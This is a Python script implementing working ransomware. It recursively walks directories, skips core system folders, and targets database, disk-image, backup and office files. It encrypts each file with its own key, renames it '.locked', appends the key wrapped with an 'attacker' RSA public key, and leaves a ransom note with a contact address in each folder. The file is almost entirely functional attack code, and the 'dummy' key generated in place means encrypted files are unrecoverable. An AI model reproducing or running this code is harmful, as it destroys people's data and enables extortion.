import os
import sys
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.padding import PKCS1v15

# Define critical OS directories to skip so the server doesn't crash
SKIP_DIRECTORIES = ["/bin", "/sbin", "/boot", "/dev", "/etc", "/lib", "/lib64", "/proc", "/run", "/sys", "/usr"]

# Define high-value file extensions to target (or skip executables)
TARGET_EXTENSIONS = [".sql", ".db", ".vmdk", ".tar", ".gz", ".bak", ".csv", ".pdf", ".docx", ".xlsx"]

# Define the attacker's RSA public key (for demonstration, use a dummy key)
ATTACKER_PUBLIC_KEY = rsa.generate_private_key(public_exponent=65537,key_size=2048).public_key()

# Convert the public key to PEM format
PUBLIC_KEY_PEM = ATTACKER_PUBLIC_KEY.public_bytes(encoding=serialization.Encoding.PEM, format=serialization.PublicFormat.SubjectPublicKeyInfo)

# Can enter any ransom note
RANSOM_NOTE = """
Your files have been encrypted. To restore them, please contact us at example@ransom.com and provide the encrypted key found at the end of each file.
"""

def generate_random_aes_key():
    """Generate a random AES key."""
    return Fernet.generate_key()

def encrypt_file_contents(file_path, key):
    """Encrypt the contents of a file using the provided key."""
    with open(file_path, 'rb') as file:
        data = file.read()
    fernet = Fernet(key)
    encrypted_data = fernet.encrypt(data)
    with open(file_path, 'wb') as file:
        file.write(encrypted_data)

def rename_file(old_path, new_path):
    """Rename a file."""
    os.rename(old_path, new_path)

def rsa_encrypt(data, public_key):
    """Encrypt data using RSA public key."""
    encrypted_data = public_key.encrypt(data, PKCS1v15())
    return encrypted_data

def append_key_to_file(file_path, key):
    """Append the encrypted key to the end of the file."""
    with open(file_path, 'ab') as file:
        file.write(key)

def write_file(file_path, content):
    """Write content to a file."""
    with open(file_path, 'w') as file:
        file.write(content)

def list_contents(directory):
    """List the contents of a directory."""
    return [os.path.join(directory, item) for item in os.listdir(directory)]

def scan_and_encrypt(current_directory):
    """Recursively scan and encrypt files in the current directory."""
    if current_directory in SKIP_DIRECTORIES:
        return

    for item_path in list_contents(current_directory):
        if os.path.isdir(item_path):
            # Recursively dive deeper into subfolders
            scan_and_encrypt(item_path)
        elif os.path.isfile(item_path):
            # Check if the file is worth encrypting and isn't already locked
            if any(item_path.endswith(ext) for ext in TARGET_EXTENSIONS) and not item_path.endswith(".locked"):
                # Generate a unique fast key (AES) for this specific file
                file_key = generate_random_aes_key()
                
                # Encrypt the file's data and append the locked extension
                encrypt_file_contents(item_path, file_key)
                new_path = item_path + ".locked"
                rename_file(item_path, new_path)
                
                # Lock the file_key using the attacker's embedded RSA public key
                encrypted_key = rsa_encrypt(file_key, ATTACKER_PUBLIC_KEY)
                append_key_to_file(new_path, encrypted_key)

                # Drop instructions in every folder touched
                write_file(os.path.join(os.path.dirname(new_path), "README_RESTORE.txt"), RANSOM_NOTE)

scan_and_encrypt("/home/user/test_directory")
